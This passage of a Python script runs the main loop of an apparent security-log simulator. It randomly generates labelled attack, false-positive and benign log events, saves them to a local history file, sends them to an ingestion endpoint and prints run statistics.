    print(f"{BOLD}{CYAN}Startup history backfill is disabled; events will be sent at the configured interval.{RESET}")
    
    try:
        while True:
            now = time.time()
            # Check duration limit
            if args.duration > 0 and (now - start_time) >= args.duration:
                print(f"\n{BOLD}{GREEN}Specified duration completed. Exiting simulator.{RESET}")
                break
                
            # Throttle loop to match the random interval
            elapsed = now - last_event_time
            if elapsed < next_interval:
                time.sleep(max(0.1, next_interval - elapsed))
                continue
                
            last_event_time = time.time()
            print(f"Event triggered! Scheduling next event in {next_interval:.1f}s...")
            next_interval = max(0.5, args.interval + random.uniform(-0.5, 0.5))
            
            # Use original_datetime.now() to sync with local computer time (IST) for real-time chart updates
            SIMULATED_TIME = original_datetime.now()
            
            num_scenarios = 1
                
            logs_to_send = []
            scenario_name = ""
            is_critical = False
            
            for step in range(num_scenarios):
                # Shift simulated time slightly for each log inside the batch
                SIMULATED_TIME += datetime.timedelta(seconds=random.randint(1, 3), milliseconds=random.randint(100, 900))
                
                # Determine if this iteration triggers an attack or a general log
                roll_attack = random.random()
                if args.scenario != "random" or roll_attack < args.attack_ratio:
                    is_critical = True
                    
                    # Malicious Attack Scenario (True Positive)
                    if args.scenario != "random":
                        attack_type = SCENARIO_BY_ID[args.scenario]
                    else:
                        attack_type = random.choice(ATTACK_SCENARIOS)[1:]
                    scenario_name, generator = attack_type
                    print(f"{BOLD}{RED}[SIMULATION] Generating synthetic sequence: {scenario_name}{RESET}")
                    if args.scenario == "ssh-brute-force":
                        logs_to_send.extend(generator(args.attempts, args.event_interval))
                    else:
                        logs_to_send.extend(generator())
                    count_tp += 1
                    
                else:
                    # General Scenario (Benign or False Positive)
                    roll_fp = random.random()
                    if roll_fp < 0.25: # 25% chance of False Positive, 75% benign
                        # False Positive Scenario
                        fp_type = random.choice([
                            ("SQLi False Positive Search", gen_fp_sqli),
                            ("XSS False Positive Code Snippet", gen_fp_xss),
                            ("Scan False Positive Health Check", gen_fp_scan)
                        ])
                        scenario_name, generator = fp_type
                        print(f"{BOLD}{YELLOW}[FALSE POSITIVE] Generating: {scenario_name}{RESET}")
                        logs_to_send.append(generator())
                        count_fp += 1
                    else:
                        # Benign Scenario
                        benign_type = random.choice([
                            ("Accepted SSH Auth Login", gen_benign_auth),
                            ("Normal GET/POST Web Request", gen_benign_web),
                            ("Cron / Disk System Status Update", gen_benign_system),
                            ("Outbound Routing Firewall Rule", gen_benign_firewall)
                        ])
                        scenario_name, generator = benign_type
                        print(f"{GREEN}[BENIGN] Generating: {scenario_name}{RESET}")
                        logs_to_send.append(generator())
                        count_benign += 1
            
            if logs_to_send:
                # Save logs locally for further analysis
                try:
                    with open("simulation_history.jsonl", "a") as f:
                        for log in logs_to_send:
                            # Attach metadata indicating type/scenario
                            log_copy = log.copy()
                            log_copy["simulation_metadata"] = {
                                "scenario_type": "ATTACK" if is_critical else "GENERAL",
                                "scenario_name": scenario_name
                            }
                            f.write(json.dumps(log_copy) + "\n")
                except Exception as e:
                    print(f"  {RED}Error saving log locally: {e}{RESET}")
                    
                if args.scenario != "random":
                    for index, log in enumerate(logs_to_send):
                        if index:
                            time.sleep(args.event_interval)
                        print(f"  -> Msg: {log['message']}")
                        status, res = send_logs(args.url, [log], args.async_mode)
                        if status == 201:
                            print(f"  {BOLD}{CYAN}Response: Status 201 Created | Ingested: {res.get('count', 0)} log(s) | Result: {res.get('status')}{RESET}")
                        else:
                            print(f"  {BOLD}{RED}Response ERROR (Status {status}): {res}{RESET}")
                    break
                else:
                    for log in logs_to_send:
                        print(f"  -> Msg: {log['message']}")
                    status, res = send_logs(args.url, logs_to_send, args.async_mode)

                    if status == 201:
                        print(f"  {BOLD}{CYAN}Response: Status 201 Created | Ingested: {res.get('count', 0)} log(s) | Result: {res.get('status')}{RESET}")
                    else:
                        print(f"  {BOLD}{RED}Response ERROR (Status {status}): {res}{RESET}")
            
    except KeyboardInterrupt:
        print(f"\n{BOLD}{YELLOW}Simulation suspended by user.{RESET}")
    finally:
        total_time = time.time() - start_time
        print(f"\n{BOLD}{BLUE}======================================{RESET}")
        print(f"{BOLD}{BLUE}[STATS] Simulation Summary: {RESET}")
        print(f"{BOLD}{BLUE}======================================{RESET}")
        print(f"Total Run Time         : {total_time:.2f} seconds")
        print(f"Benign Logs Generated  : {GREEN}{count_benign}{RESET}")
        print(f"False Positives        : {YELLOW}{count_fp}{RESET}")
        print(f"Attack Sequences Run   : {RED}{count_tp}{RESET}")
        print(f"{BOLD}{BLUE}======================================{RESET}\n")

if __name__ == "__main__":
    main()
